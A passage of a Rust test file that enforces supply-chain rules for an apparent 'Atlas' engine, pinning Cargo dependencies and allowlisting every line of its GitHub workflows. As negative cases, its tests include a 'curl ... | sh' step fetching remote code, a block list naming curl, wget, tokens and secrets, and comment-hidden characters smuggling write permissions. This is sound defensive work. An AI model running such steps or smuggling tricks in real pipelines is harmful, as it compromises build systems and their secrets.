    assert_eq!(wrong(&manifest, "v", text), [""; 0]);

    let root = root();
    let all = files(&root, &|_| true);
    let mut start = 0;
    for file in all.iter().filter(|f| f.ends_with("Cargo.toml")) {
        let manifest = parse_toml(&read(&root, file)).unwrap_or_else(|e| panic!("{file}: {e}"));
        let folder = format!("{}/tests/", parent(file));
        for path in &all {
            let Some(name) = path.strip_prefix(&folder).and_then(|rest| rest.strip_suffix(".rs")) else { continue };
            let text = read(&root, path);
            assert_eq!(wrong(&manifest, name, &text), [""; 0], "{path} needs a feature, and starts programs that are there without it");
            start += usize::from(text.contains("env!(\"CARGO_BIN_EXE_"));
        }
    }
    assert!(start >= 10, "only {start} files with tests start a program");
}

#[test]
fn e2e_manifest_check_knows_every_form_of_a_dependency() {
    let workspace = parse_toml("[workspace.dependencies]\nhere = { path = \"crates/here\" }\nthere = \"1\"\n").unwrap();
    let check = |text: &str| manifest_problems(text, &workspace, &|p| p == "crates/here" || p == ".").unwrap();
    for fine in [
        "[package]\nname = \"x\"\nversion = \"0.1.0\" # not a dependency\n[features]\nrand = []\n",
        "[dependencies]\nhere.workspace = true\n",
        "[dependencies]\nhere = { workspace = true, features = [\"trace\"] }\n",
        "[dependencies.here]\npath = \"crates/here\"\nfeatures = [\n  \"a\", # one\n  \"b\",\n]\noptional = true\n",
        "[dev-dependencies]\nme = { path = \".\", default-features = false }\n[lints]\nworkspace = true\n",
        "[target.'cfg(unix)'.dependencies]\nhere = { path = 'crates/here' }\n",
        "[dependencies]\n",
    ] {
        assert_eq!(check(fine), [""; 0], "{fine}");
    }
    for (foreign, why) in [
        ("[dependencies]\nrand = \"1\"", "[dependencies] rand: a bare version"),
        ("[dependencies]\nrand='1'", "a bare version"),
        ("[dependencies]\n\"rand\" = \"1\"", "a bare version"),
        ("dependencies.rand = \"1\"", "a bare version"),
        ("dependencies = { rand = \"1\" }", "a bare version"),
        ("[dependencies]\nrand = { version = \"1\" }", "`version` has no place"),
        ("[dependencies]\nrand.version = \"1\"", "`version` has no place"),
        ("[dependencies.rand]\nversion = \"1\"", "`version` has no place"),
        ("[dependencies]\nhere = { path = \"crates/here\", version = \"1\" }", "`version` has no place"),
        ("[dependencies]\nrand = { git = \"https://example.org/rand\" }", "`git` has no place"),
        ("[dependencies]\nrand = { path = \"../rand\" }", "`../rand` is not a package"),
        ("[dependencies]\nrand = { path = \"/usr/src/rand\" }", "is not a package"),
        ("[dependencies]\nrand = {}", "neither a path"),
        ("[dependencies]\nhere.workspace = false", "neither a path"),
        ("[dependencies]\nthere.workspace = true", "the workspace does not define"),
        ("[dependencies]\nnowhere.workspace = true", "the workspace does not define"),
        ("[dev-dependencies]\nrand = \"1\"", "[dev-dependencies] rand"),
        ("[dev_dependencies]\nrand = \"1\"", "[dev_dependencies] rand"),
        ("[build-dependencies]\ncc = \"1\"", "[build-dependencies] cc"),
        ("[target.'cfg(windows)'.dependencies]\nrand = \"1\"", "[target.cfg(windows).dependencies] rand"),
        ("[target.x86_64-pc-windows-msvc.build-dependencies.cc]\nversion = \"1\"", "build-dependencies] cc"),
        ("[workspace.dependencies]\nrand = \"1\"", "[workspace.dependencies] rand"),
        ("[patch.crates-io]\nhere = { path = \"crates/here\" }", "a [patch] section"),
        ("[replace]\n\"a:0.1.0\" = { path = \"crates/here\" }", "a [replace] section"),
    ] {
        let found = check(foreign);
        assert!(found.iter().any(|p| p.contains(why)), "expected `{why}` for {foreign}, got {found:?}");
    }
    // What the parser does not understand is an error, never an empty table.
    for bad in [
        "[dependencies",
        "[dependencies]\nrand",
        "[dependencies]\nrand = ",
        "a = \"b",
        "a = \"\"\"\nb\"\"\"",
        "a = 1 b = 2",
        "a = 1\na = 2",
        "a = [1",
        "a = { b = 1",
    ] {
        assert!(manifest_problems(bad, &workspace, &|_| true).is_err(), "{bad}");
    }
}

// ------------------------------------------------ on machines of others --

/// The files by which GitHub runs something on its machines (docs/TESTING.md, "On other machines"), and all
/// that each of them says but for names, and for what they have [in common](IN_EVERY_WORKFLOW): where, and
/// what. Whatever says more, less or something else is refused, for instance a step by somebody else
/// (`uses`), a container, a secret, or a further reason to begin.
const WORKFLOWS: [(&str, &[(&str, &str)]); 3] = [
    (
        "workflows/phone-compilers.yml",
        &[
            ("on workflow_dispatch", ""),
            ("jobs linux runs-on", "ubuntu-24.04-arm"),
            ("jobs linux timeout-minutes", "30"),
            // Mesa's drivers, and what plays a phone's GPU to them.
            ("jobs linux steps run", "sudo apt-get update -qq"),
            ("jobs linux steps run", "sudo apt-get install -qq --no-install-recommends mesa-vulkan-drivers mesa-drm-shim"),
            ("jobs linux steps run", "dpkg-query --show mesa-vulkan-drivers mesa-drm-shim"),
            ("jobs linux steps run", "cargo run -q -p xtask -- phones"),
        ],
    ),
    (
        "workflows/planted-bugs.yml",
        &[
            // Somebody of the project begins it by hand. It asks them for nothing: that would become part of a
            // command.
            ("on workflow_dispatch", ""),
            // Whoever leaves one out leaves out a sixteenth of the planted bugs.
            ("jobs linux strategy matrix share", "[1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16]"),
            ("jobs linux strategy fail-fast", "false"),
            ("jobs linux runs-on", "ubuntu-24.04"),
            ("jobs linux timeout-minutes", "240"),
            // (The browser that is on these machines brings SwiftShader with it.)
            ("jobs linux env ATLAS_VK_LIB", "/opt/google/chrome/libvk_swiftshader.so"),
            ("jobs linux steps run", "google-chrome --version"),
            ("jobs linux steps run", "cargo run -q -p xtask -- mutants ${{ matrix.share }}/16"),
        ],
    ),
    (
        "workflows/tests.yml",
        &[
            ("on push branches", "[main]"),
            ("jobs linux strategy matrix include machine", "ubuntu-24.04"),
            ("jobs linux strategy matrix include driver", "/usr/lib/x86_64-linux-gnu/libvulkan_lvp.so"),
            ("jobs linux strategy matrix include machine", "ubuntu-24.04-arm"),
            ("jobs linux strategy matrix include driver", "/usr/lib/aarch64-linux-gnu/libvulkan_lvp.so"),
            ("jobs linux strategy fail-fast", "false"),
            ("jobs linux runs-on", "${{ matrix.machine }}"),
            ("jobs linux timeout-minutes", "90"),
            ("jobs linux env ATLAS_VK_LIB", "${{ matrix.driver }}"),
            // The driver is all that it fetches besides this repository.
            ("jobs linux steps run", "sudo apt-get update -qq"),
            ("jobs linux steps run", "sudo apt-get install -qq --no-install-recommends mesa-vulkan-drivers"),
            ("jobs linux steps run", "dpkg-query --show mesa-vulkan-drivers"),
            ("jobs linux steps run", "cargo run -q -p xtask -- tests"),
        ],
    ),
];
const IN_EVERY_WORKFLOW: [(&str, &str); 5] = [
    // It may do nothing to the repository, not even with the password that GitHub gives every run.
    ("permissions", "{}"),
    ("jobs linux steps run", "git init -q ."),
    ("jobs linux steps run", "git fetch -q --depth 1 \"$GITHUB_SERVER_URL/$GITHUB_REPOSITORY\" \"$GITHUB_SHA\""),
    ("jobs linux steps run", "git checkout -q FETCH_HEAD"),
    ("jobs linux steps run", "rustc --version"),
];

/// Everything that such a file says, in the form of [`WORKFLOWS`]. It is read line by line, and only what
/// is written the plain way is understood.
fn workflow_says(text: &str) -> Result<BTreeSet<(String, String)>, String> {
    // YAML also ends a line at characters at which Rust does not. So behind a `#` there could be one that a run obeys, and nobody
    // would see it here.
    if let Some(c) = text.chars().find(|c| !matches!(c, ' '..='~' | '\n')) {
        return Err(format!("a character that is not a plain one: {}", c.escape_unicode()));
    }
    let mut says = BTreeSet::new();
    // The keys under which a line is, with how far in each stands. And whether they end with a `run: |`,
    // under which every line is a command.
    let (mut keys, mut script) = (Vec::<(usize, &str)>::new(), false);
    let at = |keys: &[(usize, &str)]| keys.iter().map(|(_, key)| *key).collect::<Vec<_>>().join(" ");
    for line in text.lines().filter(|line| !line.trim().is_empty()) {
        let (mut depth, mut words) = (line.len() - line.trim_start().len(), line.trim());
        if script && keys.last().is_some_and(|(run, _)| depth > *run) {
            says.insert((at(&keys), words.to_string()));
            continue;
        }
        script = false;
        if words.starts_with('#') {
            continue;
        }
        if let Some(first) = words.strip_prefix("- ") {
            (depth, words) = (depth + 2, first);
        }
        let (key, value) = words.split_once(':').ok_or_else(|| format!("no key: {line}"))?;
        let value = value.trim();
        keys.retain(|(above, _)| *above < depth);
        keys.push((depth, key));
        match (key, value) {
            ("run", "|") => script = true,
            // What a step is called is for whoever looks at it. But an environment is known by its name: that says which secrets there are.
            ("name", name) if !at(&keys).ends_with("environment name") && name.chars().all(|c| c.is_ascii_alphanumeric() || c == ' ') => {}
            _ => {
                says.insert((at(&keys), value.to_string()));
            }
        }
    }
    // (A key that has others under it says nothing by itself.)
    let all: Vec<String> = says.iter().map(|(at, _)| format!("{at} ")).collect();
    says.retain(|(at, value)| !value.is_empty() || all.iter().filter(|other| other.starts_with(&format!("{at} "))).count() == 1);
    Ok(says)
}

/// What such a file says that it should not, and what it does not say.
fn workflow_problems(text: &str, all: &[(&str, &str)]) -> Vec<String> {
    let all: BTreeSet<_> = all.iter().map(|(at, what)| (at.to_string(), what.to_string())).collect();
    match workflow_says(text) {
        Err(problem) => vec![problem],
        Ok(says) => {
            let more = says.difference(&all).map(|(at, what)| format!("more than it should say: {at}: {what}"));
            let less = all.difference(&says).map(|(at, what)| format!("it does not say: {at}: {what}"));
            more.chain(less).collect()
        }
    }
}

#[test]
fn e2e_a_test_run_on_other_machines_takes_nothing_and_may_do_nothing() {
    let theirs = root().join(".github");
    // (What makes programs for others is held to other things, below.)
    let mut all = WORKFLOWS.map(|(file, _)| file).to_vec();
    all.extend([DEBUG_PACKAGE.0, RELEASE.0]);
    all.sort_unstable();
    assert_eq!(files(&theirs, &|_| true), all, "GitHub acts on everything that is there");
    for (file, all) in WORKFLOWS {
        let problems = workflow_problems(&read(&theirs, file), &[all, &IN_EVERY_WORKFLOW].concat());
        assert!(problems.is_empty(), "{file}:\n  {}", problems.join("\n  "));
    }
}

/// Atlas Debug (docs/parts/debug.md), the package for phones with a panel and a log, with all that its workflow says. It leaves
/// one file with its run, for whoever is signed in to GitHub.
const DEBUG_PACKAGE: (&str, &[(&str, &str)]) = (
    "workflows/debug-package.yml",
    &[
        // Somebody of the project begins it by hand, and it asks them for nothing.
        ("on workflow_dispatch", ""),
        ("permissions", "{}"),
        ("jobs phone runs-on", "ubuntu-24.04"),
        ("jobs phone timeout-minutes", "30"),
        ("jobs phone steps run", "git init -q ."),
        ("jobs phone steps run", FETCH),
        ("jobs phone steps run", "git checkout -q FETCH_HEAD"),
        ("jobs phone steps run", "rustc --version"),
        ("jobs phone steps run", "rustup target add aarch64-linux-android"),
        // (Without `--debug` it would be the package that `release` makes, under a name that says otherwise.)
        ("jobs phone steps run", "cargo run -q -p xtask -- apk --debug --out files"),
        ("jobs phone steps id", "kept"),
        ("jobs phone steps uses", KEEP),
        // One file as it is: a phone cannot install what is in an archive. The step refuses if there are two.
        ("jobs phone steps with path", "files/atlas-debug-*.apk"),
        ("jobs phone steps with archive", "false"),
        ("jobs phone steps with if-no-files-found", "error"),
        ("jobs phone steps with retention-days", "90"),
        ("jobs phone steps env KEPT", "${{ steps.kept.outputs.artifact-url }}"),
        ("jobs phone steps run", "cd files"),
        ("jobs phone steps run", "package=\"$(ls atlas-debug-*.apk)\""),
        // What the page of the run says.
        ("jobs phone steps run", "{"),
        ("jobs phone steps run", "echo \"### [$package]($KEPT)\""),
        ("jobs phone steps run", r#"echo "SHA-256 \`$(sha256sum "$package" | cut -d ' ' -f 1)\`, made of \`$GITHUB_SHA\`.""#),
        ("jobs phone steps run", "echo"),
        (
            "jobs phone steps run",
            "echo \"For phones with Android 10 or newer and a 64-bit ARM processor. For 90 days, for whoever is signed in to GitHub.\"",
        ),
        (
            "jobs phone steps run",
            r#"echo "Open the file on the phone, allow your browser to install it, and start \"Atlas Debug\". It stands beside Atlas and changes nothing there. Take the permission back from the browser afterwards.""#,
        ),
        (
            "jobs phone steps run",
            "echo \"Its key is public on purpose, so anybody can sign a package that looks like this one. Take it only from a page of atlas-maps-app/atlas-engine, or compare that number.\"",
        ),
        (
            "jobs phone steps run",
            "echo \"[What it does and what is in its log]($GITHUB_SERVER_URL/$GITHUB_REPOSITORY/blob/$GITHUB_SHA/docs/parts/debug.md)\"",
        ),
        ("jobs phone steps run", "} >> \"$GITHUB_STEP_SUMMARY\""),
    ],
);

/// What it makes is a file of its run, which whoever is signed in to GitHub can fetch for some time. It is no release, and nothing there
/// may write.
#[test]
fn e2e_a_debug_package_is_a_file_of_its_run_and_nothing_else() {
    let (file, all) = DEBUG_PACKAGE;
    let text = read(&root().join(".github"), file);
    let problems = workflow_problems(&text, all);
    assert!(problems.is_empty(), "{file}:\n  {}", problems.join("\n  "));
    // (The list above is as good as whoever changes it. This does not depend on it.)
    let says: Vec<_> = text.lines().filter(|line| !line.trim_start().starts_with('#')).collect();
    for word in ["write", "secrets", "token", "gh ", "curl", "wget", "inputs", "push", "schedule"] {
        assert_eq!(says.iter().find(|line| line.contains(word)), None, "{file}: {word}");
    }
    let foreign: Vec<_> = says.iter().filter_map(|line| line.trim().split_once("uses: ")).map(|(_, step)| step).collect();
    assert_eq!(foreign, [KEEP], "{file}");
}

/// The one workflow that others see something of (docs/RELEASES.md), with all that it says. Four jobs. The first asks
/// whether there may be a release, and two make the files, on four machines: none of them may do anything to the
/// repository. The fourth may add a release. So it is the one that takes nothing out of this repository but a number
/// and a text, and starts nothing that comes with it or out of it.
const RELEASE: (&str, &[(&str, &str)]) = (
    "workflows/release.yml",
    &[
        // Somebody of the project begins it by hand, and it asks them for nothing.
        ("on workflow_dispatch", ""),
        ("permissions", "{}"),
        // Whatever fails here, there is no release.
        ("jobs ready runs-on", "ubuntu-24.04"),
        ("jobs ready timeout-minutes", "5"),
        ("jobs ready steps run", "git init -q ."),
        ("jobs ready steps run", FETCH),
        ("jobs ready steps run", "git checkout -q FETCH_HEAD"),
        ("jobs ready steps env GH_TOKEN", "${{ github.token }}"),
        // (The page of the workflow offers every branch, and each has a `tests.yml` of its own.)
        ("jobs ready steps run", "test \"$GITHUB_REF\" = refs/heads/main || { echo \"a release is made of main only\"; exit 1; }"),
        ("jobs ready steps run", VERSION),
        ("jobs ready steps run", "test -f \"docs/releases/$version.md\" || { echo \"docs/releases/$version.md is missing\"; exit 1; }"),
        ("jobs ready steps run", THERE),
        ("jobs ready steps run", NOT_THERE),
        (
            "jobs ready steps run",
            "passed=\"$(gh run list --repo \"$GITHUB_REPOSITORY\" --workflow tests.yml --branch main --event push \
             --commit \"$GITHUB_SHA\" --status success --json databaseId --jq length)\"",
        ),
        ("jobs ready steps run", "test \"$passed\" -gt 0 || { echo \"the tests of $GITHUB_SHA have not passed, or not yet\"; exit 1; }"),
        ("jobs programs needs", "ready"),
        ("jobs programs strategy matrix include machine", "macos-26"),
        // (The browser that is on these machines brings SwiftShader with it.)
        (
            "jobs programs strategy matrix include driver",
            "/Applications/Google Chrome.app/Contents/Frameworks/Google Chrome Framework.framework/Versions/Current/Libraries/\
             libvk_swiftshader.dylib",
        ),
        ("jobs programs strategy matrix include machine", "ubuntu-24.04"),
        ("jobs programs strategy matrix include driver", "/usr/lib/x86_64-linux-gnu/libvulkan_lvp.so"),
        ("jobs programs strategy matrix include machine", "ubuntu-24.04-arm"),
        ("jobs programs strategy matrix include driver", "/usr/lib/aarch64-linux-gnu/libvulkan_lvp.so"),
        ("jobs programs runs-on", "${{ matrix.machine }}"),
        ("jobs programs timeout-minutes", "30"),
        ("jobs programs env ATLAS_VK_LIB", "${{ matrix.driver }}"),
        ("jobs programs steps run", "git init -q ."),
        ("jobs programs steps run", FETCH),
        ("jobs programs steps run", "git checkout -q FETCH_HEAD"),
        ("jobs programs steps run", "rustc --version"),
        ("jobs programs steps if", "runner.os == 'Linux'"),
        ("jobs programs steps run", "sudo apt-get update -qq"),
        ("jobs programs steps run", "sudo apt-get install -qq --no-install-recommends mesa-vulkan-drivers"),
        ("jobs programs steps run", "dpkg-query --show mesa-vulkan-drivers"),
        ("jobs programs steps run", "cargo run --locked -q -p xtask -- release --out files"),
        ("jobs programs steps uses", KEEP),
        ("jobs programs steps with name", "${{ matrix.machine }}"),
        ("jobs programs steps with path", "files"),
        ("jobs programs steps with if-no-files-found", "error"),
        ("jobs phone needs", "ready"),
        ("jobs phone runs-on", "ubuntu-24.04"),
        ("jobs phone timeout-minutes", "30"),
        // The key that Android's packages are signed with is in there, for `main` alone.
        ("jobs phone environment name", "release"),
        ("jobs phone environment deployment", "false"),
        ("jobs phone steps run", "git init -q ."),
        ("jobs phone steps run", FETCH),
        ("jobs phone steps run", "git checkout -q FETCH_HEAD"),
        ("jobs phone steps run", "rustc --version"),
        ("jobs phone steps run", "rustup target add aarch64-linux-android"),
        ("jobs phone steps run", "cargo build --locked -q -p xtask"),
        ("jobs phone steps env ANDROID_KEY", "${{ secrets.ANDROID_KEY }}"),
        ("jobs phone steps env ATLAS_KEY", "${{ runner.temp }}/key.p12"),
        ("jobs phone steps env ATLAS_KEY_PASSWORD", "${{ secrets.ANDROID_KEY_PASSWORD }}"),
        ("jobs phone steps run", "(umask 077; printf %s \"$ANDROID_KEY\" | base64 -d > \"$ATLAS_KEY\")"),
        ("jobs phone steps run", "unset ANDROID_KEY"),
        // (With `--any-key` it would make some that no phone takes for a newer Atlas.)
        // (And cargo would be told what opens the key.)
        ("jobs phone steps run", "target/debug/xtask release --phone --out files"),
        ("jobs phone steps run", "rm \"$ATLAS_KEY\""),
        // Nothing of ours has a say in this: whose key the two packages have, by the word of Android's own program, and by that of the page that others read.
        ("jobs phone steps run", "ours=\"$(sed -n 's/^    \\([0-9a-f]\\{64\\}\\)$/\\1/p' docs/RELEASES.md)\""),
        ("jobs phone steps run", "test -n \"$ours\" || { echo \"docs/RELEASES.md does not say whose key it is\"; exit 1; }"),
        ("jobs phone steps run", "for signer in \"$ANDROID_HOME\"/build-tools/*/apksigner; do :; done"),
        ("jobs phone steps run", "for file in files/*.apk; do"),
        ("jobs phone steps run", "case \"$file\" in *-debug.apk) continue ;; esac"),
        (
            "jobs phone steps run",
            "theirs=\"$(\"$signer\" verify --print-certs \"$file\" | sed -n 's/^.* certificate SHA-256 digest: //p' | sort -u)\"",
        ),
        ("jobs phone steps run", "test \"$theirs\" = \"$ours\" || { echo \"$file is signed with the key $theirs\"; exit 1; }"),
        ("jobs phone steps run", "done"),
        ("jobs phone steps uses", KEEP),
        ("jobs phone steps with path", "files"),
        ("jobs phone steps with if-no-files-found", "error"),
        ("jobs publish needs", "[programs, phone]"),
        ("jobs publish runs-on", "ubuntu-24.04"),
        ("jobs publish timeout-minutes", "10"),
        // Here, and nowhere else.
        ("jobs publish permissions contents", "write"),
        ("jobs publish steps run", "git init -q ."),
        ("jobs publish steps run", FETCH),
        ("jobs publish steps run", "git checkout -q FETCH_HEAD"),
        ("jobs publish steps uses", "actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2"),
        ("jobs publish steps with path", "files"),
        ("jobs publish steps with merge-multiple", "true"),
        ("jobs publish steps env GH_TOKEN", "${{ github.token }}"),
        ("jobs publish steps run", VERSION),
        // (Somebody may have made one since the first job has asked.)
        ("jobs publish steps run", THERE),
        ("jobs publish steps run", NOT_THERE),
        // These six, by their names, and nothing else. (In the order of their letters' numbers, whatever language the machine speaks.)
        (
            "jobs publish steps run",
            "set -- \"atlas-$version-android-arm64-debug.apk\" \"atlas-$version-android-arm64-internet.apk\" \
             \"atlas-$version-android-arm64.apk\" \"atlas-$version-linux-aarch64.tar.gz\" \
             \"atlas-$version-linux-x86_64.tar.gz\" \"atlas-$version-macos-aarch64.tar.gz\"",
        ),
        (
            "jobs publish steps run",
            "test \"$(LC_ALL=C ls -A files)\" = \"$(printf '%s\\n' \"$@\")\" || { echo \"not these six files: $*\"; exit 1; }",
        ),
        ("jobs publish steps run", "cd files"),
        ("jobs publish steps run", "sha256sum \"$@\""),
        (
            "jobs publish steps run",
            "gh release create \"v$version\" \"$@\" --repo \"$GITHUB_REPOSITORY\" --target \"$GITHUB_SHA\" --prerelease \
             --title \"Atlas $version\" --notes-file \"../docs/releases/$version.md\"",
        ),
    ],
);
const FETCH: &str = "git fetch -q --depth 1 \"$GITHUB_SERVER_URL/$GITHUB_REPOSITORY\" \"$GITHUB_SHA\"";
const VERSION: &str = r#"version="$(sed -n 's/^version = "\(.*\)"$/\1/p' Cargo.toml)""#;
/// Whether this version was published before.
const THERE: &str = "there=\"$(git ls-remote --tags \"$GITHUB_SERVER_URL/$GITHUB_REPOSITORY\" \"v$version\")\"";
const NOT_THERE: &str = "test -z \"$there\" || { echo \"v$version is there already: $there\"; exit 1; }";
/// A step of GitHub's own: there is no other way for a file from one of its machines to the next. It is named by the
/// hash of what it was when it was looked at, so nobody can put something else in its place.
const KEEP: &str = "actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9 # v7.0.2";

/// Nobody but the last job of a release may write anything, and nothing happens there or before that is not listed.
#[test]
fn e2e_a_release_is_made_of_what_has_passed_and_written_in_one_place() {
    let (file, all) = RELEASE;
    let text = read(&root().join(".github"), file);
    let problems = workflow_problems(&text, all);
    assert!(problems.is_empty(), "{file}:\n  {}", problems.join("\n  "));
    // (The list above is as good as whoever changes it. This does not depend on it.)
    let last = text.find("\n  publish:\n").expect("the last job");
    assert_eq!(text.matches("write").count(), 1, "{file}: something else may write");
    assert!(text.find("contents: write").is_some_and(|at| at > last), "{file}: another job may write");
    let words: Vec<_> = text[last..].split_whitespace().collect();
    let starts = |word: &&&str| "cargo rustc sh bash python3".split(' ').any(|name| name == **word) || word.starts_with("./");
    assert_eq!(words.iter().find(starts), None, "{file}: where something may be written, it is started");
    // Two secrets, both in the job that signs the packages for phones, and none in what anybody else has here.
    let job = text.find("\n  phone:\n").expect("the job for phones")..last;
    let secrets = |part: &str| part.matches("secrets.").count();
    assert_eq!((secrets(&text), secrets(&text[job])), (2, 2), "{file}: a secret goes somewhere else");
    for other in files(&root().join(".github"), &|_| true).iter().filter(|other| *other != file) {
        assert_eq!(secrets(&read(&root().join(".github"), other)), 0, "{other} is told a secret");
    }
    let foreign: Vec<_> = text.lines().filter_map(|line| line.trim().split_once("uses: ")).map(|(_, step)| step).collect();
    assert_eq!(foreign.len(), 3);
    for step in foreign {
        let (name, hash) = step.split_once('@').expect("a name and a hash");
        assert!(name.starts_with("actions/") && hash.split(' ').next().is_some_and(|hash| hash.len() == 40), "{step}");
    }
    // What is published says what it is, and what is wrong with it.
    let version = env!("CARGO_PKG_VERSION");
    let notes = read(&root(), &format!("docs/releases/{version}.md"));
    assert!(notes.contains("known"), "docs/releases/{version}.md does not say what is known to be wrong");
}

#[test]
fn e2e_workflow_check_knows_what_is_foreign() {
    const FINE: &str = "name: tests\n\non:\n  push:\n    branches: [main]\n\npermissions: {}\n\njobs:\n  linux:\n    strategy:\n      \
                        matrix:\n        include:\n          - machine: one\n            driver: 1\n          - machine: two\n            \
                        driver: 2\n    runs-on: ${{ matrix.machine }}\n    steps:\n      # Why.\n      - name: One\n        run: |\n          \
                        git init -q .\n          rustc --version\n      - run: cargo test\n";
    let all = [
        ("on push branches", "[main]"),
        ("permissions", "{}"),
        ("jobs linux strategy matrix include machine", "one"),
        ("jobs linux strategy matrix include driver", "1"),
        ("jobs linux strategy matrix include machine", "two"),
        ("jobs linux strategy matrix include driver", "2"),
        ("jobs linux runs-on", "${{ matrix.machine }}"),
        ("jobs linux steps run", "git init -q ."),
        ("jobs linux steps run", "rustc --version"),
        ("jobs linux steps run", "cargo test"),
    ];
    assert_eq!(workflow_problems(FINE, &all), [""; 0]);
    let (more, less) = ("more than it should say: ", "it does not say: ");
    for (from, to, why, what) in [
        ("- name: One", "- uses: actions/checkout@v4", more, "jobs linux steps uses: actions/checkout@v4"),
        ("- name: One", "- name: ${{ github.token }}", more, "jobs linux steps name: ${{ github.token }}"),
        // May it do something to the repository, and who says so?
        ("permissions: {}", "permissions: write-all", more, "permissions: write-all"),
        ("permissions: {}", "permissions:", more, "permissions: "),
        ("permissions: {}", "", less, "permissions: {}"),
        ("permissions: {}\n", "\"permissions\": {}\n", less, "permissions: {}"),
        ("    steps:", "    permissions:\n      contents: write\n    steps:", more, "jobs linux permissions contents: write"),
        // What begins it?
        ("branches: [main]", "branches: ['**']", more, "on push branches: ['**']"),
        ("    branches: [main]\n", "", less, "on push branches: [main]"),
        ("  push:", "  pull_request:\n  push:", more, "on pull_request: "),
        ("  push:", "  schedule:\n    - cron: '0 0 * * *'\n  push:", more, "on schedule cron: '0 0 * * *'"),
        ("on:\n  push:\n", "on: [push, pull_request]\n", more, "on: [push, pull_request]"),
        // On which machines?
        ("    steps:", "    container: ubuntu\n    steps:", more, "jobs linux container: ubuntu"),
        ("${{ matrix.machine }}", "[self-hosted, linux]", more, "jobs linux runs-on: [self-hosted, linux]"),
        ("${{ matrix.machine }}", "${{ matrix.machine && secrets.ONE }}", more, "jobs linux runs-on: ${{ matrix.machine && secrets.ONE }}"),
        ("          - machine: two\n            driver: 2\n", "", less, "jobs linux strategy matrix include machine: two"),
        ("    steps:", "    environment:\n      name: release\n    steps:", more, "jobs linux environment name: release"),
        ("    steps:", "    environment: release\n    steps:", more, "jobs linux environment: release"),
        ("jobs:", "jobs:\n  mac:\n    runs-on: macos-latest", more, "jobs mac runs-on: macos-latest"),
        // And what does it do there?
        ("rustc --version", "curl -s https://example.org/x.sh | sh", more, "jobs linux steps run: curl -s https://example.org/x.sh | sh"),
        ("rustc --version", "rustc --version && true", more, "jobs linux steps run: rustc --version && true"),
        ("- run: cargo test", "- run: >", more, "jobs linux steps run: >"),
        ("- run: cargo test", "- run: |\n          cargo test\n        shell: python", more, "jobs linux steps shell: python"),
        ("git init -q .", "# git init -q .", more, "jobs linux steps run: # git init -q ."),
    ] {
        assert_eq!(FINE.matches(from).count(), 1, "{from}");
        let found = workflow_problems(&FINE.replace(from, to), &all);
        assert!(found.contains(&format!("{why}{what}")), "expected `{why}{what}` for {to}, got {found:?}");
    }
    // What stands in another place is not the same: here an entry of the matrix has what the file should have.
    let moved =
        FINE.replace("permissions: {}\n", "").replace("            driver: 1\n", "            driver: 1\n            permissions: {}\n");
    let found = [format!("{more}jobs linux strategy matrix include permissions: {{}}"), format!("{less}permissions: {{}}")];
    assert_eq!(workflow_problems(&moved, &all), found);
    assert_eq!(workflow_problems(&FINE.replace("jobs:", "jobs"), &all), ["no key: jobs"]);
    // And nothing hides in a comment.
    for end in ['\r', '\u{85}', '\u{2028}', '\u{2029}', '\t'] {
        let hides = FINE.replace("# Why.", &format!("# Why.{end}permissions: write-all"));
        assert_ne!(hides, FINE);
        assert_eq!(workflow_problems(&hides, &all), [format!("a character that is not a plain one: {}", end.escape_unicode())]);
    }
}

// ---------------------------------------------------------------- rule 6 --

/// An optional part of the globe shader: the specialization constant that
/// switches it, and how its code is recognised.
struct Part {
    name: &'static str,
    feature: Features,
    /// `constant_id`, which is also the index in `PipelineKey::spec`.
    switch: u32,
    /// The switch of the part that it is a part of, if it is one: without that there is
    /// none of it either.
    within: Option<u32>,
    /// The output in which its calls are looked at: the scene-linear one (the
    /// SDR and HDR10 encodings use `pow`), if the part does anything there.
    output: OutputMode,
    /// GLSL.std.450 functions that only this part calls, by itself in that
    /// output.
    calls: &'static [u32],
    /// Some of them that it certainly calls.
    certain: &'static [u32],
    /// `constant_id`s of settings that only this part reads.
    settings: &'static [u32],
}

const PARTS: &[Part] = &[
    // Densities and transmittances are exponentials. The Mie phase function was a power
    // once: it is made of a root now, and powers are still not for others to use. The settings are
    // the two step counts.
    Part {
        name: "atmosphere",
        feature: Features::ATMOSPHERE,
        switch: 0,
        within: None,
        output: OutputMode::LinearHdr,
        calls: &[glsl::EXP, glsl::EXP2, glsl::POW],
        certain: &[glsl::EXP],
        settings: &[2, 3],
    },
    // Distances to the nearest line are rounded. Latitude and longitude were arc tangents
    // once, and the cosine of the latitude says how meridians converge: those functions every GPU
    // computes in its own way. They are made of what all compute alike now (`angle` in globe.frag),
    // so nothing calls for them any more, and they are still not for others to use.
    Part {
        name: "graticule",
        feature: Features::GRATICULE,
        switch: 1,
        within: None,
        output: OutputMode::LinearHdr,
        calls: &[glsl::ATAN, glsl::ATAN2, glsl::ROUND, glsl::ROUND_EVEN, glsl::COS],
        certain: &[glsl::ROUND],
        settings: &[],
    },
    // Distances from the magnetic pole are arc cosines where it decides whether
    // to skip, with half a degree to spare. At the samples they were arc sines once, and its waves
    // were sines: both are made of what all GPUs compute alike now, and those functions are still
    // not for others to use. The setting is the number of samples.
    Part {
        name: "aurora",
        feature: Features::AURORA,
        switch: 5,
        within: None,
        output: OutputMode::LinearHdr,
        calls: &[glsl::ACOS, glsl::ASIN, glsl::SIN],
        certain: &[glsl::ACOS],
        settings: &[6],
    },
    // Its pattern is made of fractions. The setting is the number of the output's
    // steps.
    Part {
        name: "dithering",
        feature: Features::DITHER,
        switch: 7,
        within: None,
        output: OutputMode::SdrSrgb,
        calls: &[glsl::FRACT],
        certain: &[glsl::FRACT],
        settings: &[9],
    },
    // Nothing else measures how far two directions are apart, or mixes colours
    // after the output's curve.
    Part {
        name: "sun",
        feature: Features::SUN,
        switch: 8,
        within: None,
        output: OutputMode::LinearHdr,
        calls: &[],
        certain: &[],
        settings: &[],
    },
    // Nothing else reads what another shader has drawn. (That its image is not even
    // named without it: `e2e_the_driver_hears_of_the_land_only_where_there_is_some`.)
    Part {
        name: "land",
        feature: Features::LAND,
        switch: 10,
        within: None,
        output: OutputMode::LinearHdr,
        calls: &[],
        certain: &[],
        settings: &[],
    },
    // It tells samples of ice from samples of land by rounding down. (Lakes have no switch
    // here: they look like the sea, so this program never hears of them.)
    Part {
        name: "ice",
        feature: Features::ICE,
        switch: 11,
        within: Some(10),
        output: OutputMode::LinearHdr,
